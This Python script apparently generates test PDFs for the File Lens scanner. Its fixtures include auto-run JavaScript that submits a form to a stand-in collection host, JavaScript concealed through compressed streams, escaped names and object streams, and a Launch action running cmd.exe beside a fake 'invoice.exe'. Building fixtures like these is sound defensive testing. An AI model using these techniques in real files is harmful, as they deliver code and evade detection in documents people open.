# ============================================================
# ORIGINAL SOFTWARE
#
# Creator: Randy Vickers
# Software Architect: Randy Vickers
# Copyright (c) 2026 Randy Vickers
#
# License: MIT
# File Lens is distributed under the MIT License, permitting use,
# modification, redistribution, and commercial application, subject to
# preservation of the original copyright and license notices; attribution
# to File Lens by Randy Vickers is encouraged.
# See the LICENSE file.
# ============================================================
"""Writes small PDFs with known risky content for File Lens tests (src/core/testdata)."""
import sys, zlib, os

def pdf(objs, root=1):
    out = bytearray(b'%PDF-1.7\n%\xe2\xe3\xcf\xd3\n')
    offs = []
    for i, body in enumerate(objs, 1):
        offs.append(len(out))
        out += b'%d 0 obj\n' % i + body + b'\nendobj\n'
    x = len(out)
    out += b'xref\n0 %d\n0000000000 65535 f \n' % (len(objs) + 1)
    for o in offs: out += b'%010d 00000 n \n' % o
    out += b'trailer\n<< /Size %d /Root %d 0 R >>\nstartxref\n%d\n%%%%EOF\n' % (len(objs) + 1, root, x)
    return bytes(out)

def stream(data, extra=b''):
    z = zlib.compress(data)
    return b'<< /Length %d /Filter /FlateDecode %s>>\nstream\n' % (len(z), extra) + z + b'\nendstream'

page = b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>'
pages = b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>'
d = sys.argv[1]
os.makedirs(d, exist_ok=True)
# 1. JavaScript run on open, plus a link.
open(f'{d}/js-open.pdf', 'wb').write(pdf([
    b'<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>', pages,
    b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] /Annots [5 0 R] >>',
    b"<< /S /JavaScript /JS (app.alert\\('opened'\\); this.submitForm\\('https://collect.example/x'\\);) >>",
    b'<< /Type /Annot /Subtype /Link /Rect [0 0 50 50] /A << /S /URI /URI (https://example.org/help) >> >>',
]))
# 2. JavaScript in a compressed stream, reached through /Names with an escaped name (/J#61vaScript).
open(f'{d}/js-hidden.pdf', 'wb').write(pdf([
    b'<< /Type /Catalog /Pages 2 0 R /Names << /JavaScript 4 0 R >> >>', pages, page,
    b'<< /Names [(doit) 5 0 R] >>',
    b'<< /S /J#61vaScript /JS 6 0 R >>',
    stream(b'var h = "hidden"; app.launchURL("https://evil.example/");'),
]))
# 2b. A PDF 1.5 file whose JavaScript action sits inside a compressed object stream,
#     with a cross-reference stream (type-2 entries point into the object stream).
def pdf15(regular, packed):
    """regular: list of (num, body); packed: list of (num, body) placed in one ObjStm."""
    out = bytearray(b'%PDF-1.5\n%\xe2\xe3\xcf\xd3\n')
    offs = {}
    for num, body in regular:
        offs[num] = len(out); out += b'%d 0 obj\n' % num + body + b'\nendobj\n'
    stm_num = max(n for n, _ in regular + packed) + 1
    head, data = b'', b''
    for num, body in packed:
        head += b'%d %d ' % (num, len(data)); data += body + b'\n'
    offs[stm_num] = len(out)
    out += b'%d 0 obj\n' % stm_num + stream(head + data, b'/Type /ObjStm /N %d /First %d ' % (len(packed), len(head))) + b'\nendobj\n'
    xref_num = stm_num + 1
    size = xref_num + 1
    rows = bytearray()
    packed_idx = {num: i for i, (num, _) in enumerate(packed)}
    for n in range(size):
        if n == 0: rows += bytes([0]) + (0).to_bytes(4, 'big') + (65535).to_bytes(2, 'big')
        elif n in packed_idx: rows += bytes([2]) + stm_num.to_bytes(4, 'big') + packed_idx[n].to_bytes(2, 'big')
        elif n == xref_num: rows += bytes([1]) + len(out).to_bytes(4, 'big') + (0).to_bytes(2, 'big')
        else: rows += bytes([1]) + offs[n].to_bytes(4, 'big') + (0).to_bytes(2, 'big')
    x = len(out)
    z = zlib.compress(bytes(rows))
    out += b'%d 0 obj\n<< /Type /XRef /Size %d /W [1 4 2] /Root 1 0 R /Filter /FlateDecode /Length %d >>\nstream\n' % (xref_num, size, len(z)) + z + b'\nendstream\nendobj\n'
    out += b'startxref\n%d\n%%%%EOF\n' % x
    return bytes(out)
open(f'{d}/js-objstm.pdf', 'wb').write(pdf15(
    [(1, b'<< /Type /Catalog /Pages 2 0 R /Names << /JavaScript 4 0 R >> >>'), (2, pages), (3, page)],
    [(4, b'<< /Names [(packed) 5 0 R] >>'), (5, b"<< /S /JavaScript /JS (app.alert\\('from object stream'\\);) >>")],
))
# 3. Launch action and an embedded program.
open(f'{d}/launch-embed.pdf', 'wb').write(pdf([
    b'<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /Launch /Win << /F (cmd.exe) /P (/c calc.exe) >> >> /Names << /EmbeddedFiles 5 0 R >> >>',
    pages, page,
    stream(b'MZ\x90\x00 not really a program', b'/Type /EmbeddedFile '),
    b'<< /Names [(invoice.exe) 6 0 R] >>',
    b'<< /Type /Filespec /F (invoice.exe) /UF (invoice.exe) /EF << /F 4 0 R >> >>',
]))
print('written')
